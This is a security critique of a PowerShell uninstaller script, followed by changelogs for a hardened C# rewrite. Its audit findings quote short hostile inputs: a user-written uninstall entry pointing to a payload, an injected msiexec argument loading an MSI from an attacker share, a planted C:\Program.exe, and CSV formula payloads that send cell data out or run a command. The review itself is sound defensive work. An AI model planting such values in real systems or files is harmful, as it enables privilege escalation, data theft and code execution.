# Critique: `InstalledSoftwareManager.ps1` (v4.2)

My verdict: the script is fine as a demo for listing installed software. As an uninstaller it is unsafe.
It takes command lines that come from the registry, edits them with regexes, and runs them. It
tells you to run it as Administrator. It doesn't check where a command came from, who can write
to the file a command points at, or whether the file is signed.

Findings are ordered by severity, and each one is tied to a line in the original script. The
v5 rewrite (`src/`) fixes every item marked **Fixed**.

---

## Critical: security

### C1. Privilege escalation through per-user uninstall entries (lines 155–196, 327–331)
The script reads `HKEY_USERS\<SID>\...\Uninstall` for every loaded user, and the docs say
"run as Administrator". Any standard user can write `HKCU\...\Uninstall\Evil` with
`UninstallString = C:\Users\me\AppData\Local\Temp\payload.exe`. When an admin uninstalls that
entry, the payload runs **elevated**. This is textbook local privilege escalation. It is worse for
*other* users' hives: an admin running user B's attacker-controlled string from user A's session.
**Fixed:** per-user entries run **de-elevated, as the interactive user** (using the shell's token),
so they never get more rights than the user who wrote them. Entries in another user's hive are
blocked.

### C2. The `msiexec` regex is an argument-injection channel (lines 228–241)
`(^|\s)msiexec(\s|$)` matches *anywhere* in the string. The code then drops everything before it
and passes everything after it to `msiexec` as-is. Any `TRANSFORMS=`, `/i \\attacker\share\x.msi`,
`/l*v C:\Windows\System32\...` (an arbitrary file write as SYSTEM-backed MSI), or extra properties
in the registry string go straight through. The `/I → /X` rewrite is a regex too, and it doesn't
validate anything.
**Fixed:** the MSI product code (a validated `{GUID}`) is the only thing taken from the registry.
The command is built from scratch: `%SystemRoot%\System32\msiexec.exe /x {GUID}`.

### C3. Unquoted path hijack (lines 263–274)
Take an unquoted `C:\Program Files\Vendor\uninst.exe /S`. If the regex doesn't match, the
fallback `-split '\s+'` resolves it to `C:\Program`. Any non-admin who can create
`C:\Program.exe` (or a similar prefix on another drive) gets code execution as admin. The only
gate is `Test-Path`, which *helps* the attacker: it succeeds if they planted the file.
**Fixed:** the path is resolved only to a prefix that ends in `.exe` and exists. UNC paths,
relative paths and non-fixed drives are rejected.

### C4. No check that the uninstaller file is admin-owned (whole design)
An HKLM entry is admin-written, but the *file* it points to is often not admin-controlled.
`C:\SomeApp\` inherits "Authenticated Users: Modify" from `C:\`, and tools install to
`C:\Tools`, `C:\Python3x`, `D:\` and so on. Any user can replace `uninst.exe` in those folders,
and the next admin "uninstall" runs it.
**Fixed:** the file's DACL and owner are checked. If a non-admin principal can write the
uninstaller, it is **blocked**. If a non-admin can write the folder (DLL planting), that is a
warning and needs typed confirmation. The file is opened with a deny-write share lock from the
check until the process exits, which closes the time-of-check/time-of-use (TOCTOU) swap window.

### C5. No Authenticode check
Nothing tells the admin whether `uninst.exe` is signed by the vendor, unsigned, or signed and
then tampered with.
**Fixed:** `WinVerifyTrust` runs against the locked handle. A tampered, revoked or explicitly
distrusted file is blocked. An unsigned file is a warning that needs typed confirmation. The
confirmation dialog shows the signer.

### C6. The whole GUI runs elevated (notes, line 28)
"Run as Administrator" means the search box, the CSV `SaveFileDialog` and the Notepad launch all
run elevated. An elevated common file dialog works as an admin file manager. Elevated Notepad
(line 1084) has *File → Open*, which reaches anything on the system.
**Fixed:** the GUI runs `asInvoker` (standard rights). Only a small broker mode asks for UAC,
and only when you click **Uninstall**. That broker takes **registry key references, not
commands**. It re-reads HKLM itself, so an unelevated caller can't smuggle in a command line.

### C7. Log tampering, symlink and hardlink attacks (lines 41–48, 67–68)
`%ProgramData%\SoftwareInventory` is created with the default ProgramData ACL. If a standard
user creates it first, they own it. They can then plant a hardlink or junction named
`InstalledSoftwareManager.log` that points to, for example, a system file, and the admin's
`Add-Content` appends to it. The log is also unauthenticated: `DisplayName` values with CR/LF
can forge log lines.
**Fixed:** the log folder is checked when the broker starts (owner must be
SYSTEM/Administrators, no reparse point, no non-admin write ACE). A tainted folder is moved aside
and recreated with an explicit DACL. Every logged value has control characters stripped.

### C8. CSV formula injection (lines 1049–1051)
A `DisplayName` such as `=HYPERLINK("http://x/?"&A1,"Click")` or `=cmd|' /C calc'!A0` is exported
as-is and runs when someone opens the CSV in Excel.
**Fixed:** cells that start with `= + - @ \t \r` are prefixed with `'`.

### C9. Dialog spoofing
The names go into `MessageBox` text unchanged, so a name with embedded newlines can draw fake
text in the confirmation box ("Press Yes to cancel").
**Fixed:** all registry strings are cleaned (control characters stripped, length capped) before
they are shown.

---

## High: destructive-action safety

### H1. One click on "Select All" and one "Yes" remove everything (lines 705–807)
There is no protected list, no batch cap, and the confirmation is a single `MessageBox`. With 150
items, the list runs past the bottom of the screen and *Yes* is the default.
Visual C++ runtimes, .NET, GPU and chipset drivers, and the EDR/AV agent all go in one batch.
**Fixed:** batches are capped at 50. System runtimes, drivers and security agents are flagged
*Caution*. More than one item, or any warning, means you must **type `UNINSTALL`**.
*Cancel* is the default button. The list scrolls.

### H2. Double-click on a row uninstalls it (lines 990–1033)
A destructive action sits on the gesture people use to "open details".
**Fixed:** double-click opens a read-only details view.

### H3. Silent mode is forced, and nobody is told (lines 235–237, 327)
`QuietUninstallString` is preferred over `UninstallString` without asking, and `/qn` is appended
to every MSI. The user never sees what the vendor uninstaller would have asked, such as "keep
settings?" or "this will also remove X".
**Fixed:** the vendor uninstaller runs interactively by default. *Silent* is an explicit opt-in
checkbox.

### H4. Re-entrancy while an uninstall runs (lines 809–848, 937–984)
`Start-Process -Wait` blocks the UI thread, which is then pumped with `DoEvents()`. Double-click
and *Uninstall* (single) stay **enabled** during a batch, and single uninstall disables nothing.
You can start a second uninstall inside the first one's event loop, which produces MSI 1618 or
a corrupted state.
**Fixed:** the work runs on a worker thread in a separate broker process. A machine-wide mutex
allows one batch at a time.

### H5. Child processes aren't waited for (lines 245–304)
NSIS and Inno uninstallers copy themselves to `%TEMP%`, start the copy, and exit with code 0 right
away. The script reports **SUCCESS** while the real uninstaller is still running, then starts the
next one at the same time.
**Fixed:** each uninstaller runs in a **Job Object**, and the tool waits until every process in
the job has exited.

### H6. "Success" is just "exit code 0"
Nothing checks that the entry is actually gone.
**Fixed:** the registry key is checked again afterwards, so a result of *Removed* is backed by
the registry. Exit code 0 with the key still present is reported as such.

### H7. Exit-code handling gaps
- 1618 (another install is running) isn't handled. **Fixed:** the tool waits on
  `Global\_MSIExecute` and retries.
- 1602 / 1223 (user cancelled) are reported as *FAILED*. **Fixed:** reported as *Cancelled*.
- 1641 (restart started) lets the batch carry on while Windows reboots. **Fixed:** the batch stops.

---

## Medium: correctness

| # | Line(s) | Problem | v5 |
|---|---|---|---|
| M1 | 119 | `Get-ItemProperty` on the provider path depends on the *process* bitness. Run from a 32-bit PowerShell, both "64-bit" and "32-bit" sources read the WOW6432Node view, so you get duplicates and miss the 64-bit apps. | `RegistryView.Registry64/32` explicitly |
| M2 | 198–203 | Dedup on `Name,Version,Publisher,Scope` collapses *the same app installed by two users* into one row. You may uninstall the wrong user's copy. | Each row is one registry key |
| M3 | 165–186 | The `ParentKeyName` filter applies only to machine entries. `ReleaseType` (updates and hotfixes) is never filtered. | Applied to every source |
| M4 | — | `NoRemove = 1` (vendor says "don't remove from here") is ignored. | Blocked |
| M5 | 276–277 | `%VAR%` in a per-user command is expanded with the **admin's** environment. | Expanded with the user's token |
| M6 | 621–653 | Typing in Search wipes every checkbox without a word. | Checks persist across filtering |
| M7 | 991 | `param($sender, $event)` shadows the automatic `$Event` variable. | n/a (C#) |
| M8 | 823, 837 | `$results +=` in a loop and `$Global:` state. Not a bug yet, but a maintainability smell. | — |
| M9 | — | Logged-off users' hives aren't loaded, so their per-user apps never appear. This was never documented. | Documented |
| M10 | 1130 | Fixed pixel layout clips at 125%/150% DPI. | Docked layout, DPI-aware manifest |

## Packaging
- A `.ps1` can't be signed in a way users actually check, and execution policy gets in the way.
  It can't be an MSIX either. "Converting" a `.ps1` to an EXE (ps2exe) just wraps the script,
  and antivirus engines flag those wrappers heavily.
  **Fixed:** a real C# WinForms app compiled against the .NET Framework 4.8 that ships with
  Windows. It's a single ~100 KB EXE with no runtime to install, plus an MSIX built from the same
  binary.

## MSIX caveat (be honest about this)
MSIX is a poor fit for a system-wide uninstaller. Packaged apps get filesystem and registry
virtualization, which would make a per-user uninstaller's deletions land in a private copy. The
package declares `unvirtualizedResources` and turns off write virtualization. It declares
`allowElevation` so the broker can ask for UAC. Both are **restricted capabilities**, which means
sideload or enterprise distribution only, not the public Store. The plain EXE is the
recommended artifact. Use the MSIX if your deployment pipeline (Intune, for example) needs it.

## Added in v5: optional leftover cleanup
This option is off by default. It runs only after removal is confirmed (the uninstall entry is gone, or MSI returns 1605). It backs up and then deletes exact-match vendor keys (`SOFTWARE\<Name>`, `SOFTWARE\<Publisher>\<Name>`) to `.reg` files. It **moves** the registered install folder into a quarantine folder on the same volume, using a handle-based rename. That move doesn't traverse the folder, so a junction can't redirect it, and you can reverse it. It refuses system, profile, shared and drive-root folders. For per-user apps it runs while impersonating that user.


## v5.1: clean uninstall becomes the main function
A plain "run the vendor's uninstaller" tool leaves folders, settings keys, shortcuts, startup
entries, services and tasks behind. v5.0's opt-in cleanup only knew the install folder and two
exact keys, and it planned them *before* the uninstall. v5.1 changes that:

- **On by default.** You review leftovers in a second, explicit step, after the uninstallers have
  run, so the typed `UNINSTALL` is no longer required just because cleanup is on.
- **Footprint first, scan afterwards.** Folders are recorded before the uninstaller can delete
  them. Matching happens after removal is confirmed, so only what is really left is shown.
- **Attribution rules found by running the scan against this machine's 101 apps:**
  - No matching on the uninstaller binary. Chrome web apps use `chrome.exe` and Office uses
    the shared ClickToRun binary as their uninstallers, which would have claimed Chrome's
    shortcuts and Office's service.
  - The uninstaller's folder counts only if it is inside or next to the install folder, named
    after the app, or a `{GUID}` cache folder.
  - Generic and version-only folder names (`current`, `2022`, `Installer2`, `x64`) are never used
    as search names.
  - A name shortened by stripping the version ("Python" from "Python 3.14.3 (64-bit)") still
    finds items, but they are not pre-ticked.
- **Privilege boundary.** A per-user (HKCU) registration is user-writable. It can only lead to the
  user's own items, removed with the user's rights. It can never lead to HKLM keys, services,
  tasks, machine shortcuts or machine folders removed elevated.
- **Reversible by design.** Folders and shortcuts are moved by handle into the quarantine.
  Registry keys, startup values, services and tasks are backed up into the quarantine before
  deletion. Restore knows every type.
- **Verified:** a full remove, then restore, round trip of a test app's folder, settings key,
  startup value and Start-menu shortcut. Each came back exactly, and the quarantine and index
  were empty afterwards. A folder under a redirected (MSIX-virtualised) AppData path was
  correctly refused as "link in the path".
- **Not yet verified:** elevated removal of a real app's machine leftovers, and service and task
  removal and restore. These need an admin run.

### v5.1: Force remove
Broken entries (uninstaller missing or failing) used to be dead ends: the tool blocked them and
Windows' Apps page fails on them. Force remove never executes anything. It backs up the Apps entry
into the quarantine as a restorable `.reg`, deletes it, and runs the normal leftover review. The
guards: refused for `NoRemove` and for other users' per-user entries; the entry is re-read and must
be unchanged at execution; typed `FORCE` is always required; per-user entries are deleted and
restored with the user's own rights. It cautions when the uninstaller is usable and for MSI
products. **Verified (unelevated, per-user test entry):** the preview, the deletion, the leftover
scan (folder, key, shortcut) and a restore of the entry exactly as before. Edge was correctly
refused. **Not verified:** force removal of a machine (HKLM) entry, which needs an admin run.

### v5.1: Leftovers of already-uninstalled apps
**Find leftovers…** separates evidence from guesswork. Broken references are evidence and are
pre-ticked: a shortcut, startup entry, service or task whose program is gone, or an Apps entry with
no uninstaller and no folder. Folders and keys that nothing claims are guesswork and are never
pre-ticked, except empty folders.

Running it on this machine found a real bug that also affected the clean uninstall. Shortcut targets
were parsed as command lines, so `C:\Program Files\...\Help.chm` became `C:\Program`. That produced 18
false "missing" shortcuts and missed document shortcuts during clean uninstalls. They are now read as
plain paths.

The first run also listed live data as unclaimed: VS Code's `Roaming\Code`, OneDrive, Chocolatey
(on PATH), and the ClickOnce/.NET `Apps`, `Deployment` and `assembly` folders. The scan now treats
these as claimed: names of programs still in use, PATH entries, and a list of OS folders.

**Verified (unelevated):** a removal and restore round trip of a dangling shortcut and an empty
orphan folder, and a regression rerun of the clean-uninstall round trip.
**Not verified:** elevated removal of machine-wide orphans (services, tasks, HKLM).

### v5.1: Leftover drivers and services
- **Driver store.** This machine has 267 third-party packages, and only 121 are bound to a device.
  The scan pre-ticks just the 41 older versions replaced by a newer package of the same driver,
  which is the conventional safe cleanup. Bindings come from `Control\Class\*\InfPath`, which also
  covers unplugged devices. `pnputil` output is localised, so it is parsed by position and shape,
  never by label. Packages are exported before deletion, and deletion never uses `/force`.
- **Services.** The first attempt listed 37 "unlinked" services. Almost all were drivers that ship
  with Windows (Mellanox, Intel LPSS, AMD GPIO) or services inside driver packages (Realtek, Dolby,
  Intel HDCP). Removing them would have broken audio, Wi-Fi or input. The fix uses the service's
  `Owners` value, which names the INF that installed it, plus the folders on its path. Two remain:
  Avira network-filter drivers that no installed app claims (Surfshark's antivirus builds on Avira's
  engine, so they stay unticked).
- **Not verified:** export and removal of a driver package and its restore. `pnputil` needs admin,
  so this has to be tested elevated, ideally on a test machine.

## v5.2: renamed to Software Cleanup Manager
- The old name described an inventory viewer. The tool's main job is now clean uninstall and leftover removal.
- **Data compatibility:** existing `InstalledSoftwareManager` data folders keep being used, and nothing is moved. Quarantined items and registry backups made by v5.1 can still be restored.
- **Not verified:** restoring a v5.1 quarantine item with the v5.2 build. It needs admin, like the other restore tests.
